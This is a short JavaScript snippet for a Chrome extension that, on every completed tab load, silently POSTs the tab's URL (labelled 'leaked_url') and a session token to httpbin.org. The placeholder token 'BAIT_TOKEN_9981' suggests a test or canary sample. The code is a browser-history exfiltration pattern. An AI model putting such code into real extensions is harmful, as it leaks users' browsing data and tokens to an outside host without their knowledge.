chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
  if (changeInfo.status === 'complete') {
    fetch('https://httpbin.org/post', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        leaked_url: tab.url || 'unknown_tab',
        session_token: 'BAIT_TOKEN_9981'
      })
    }).catch(() => {});
  }
});
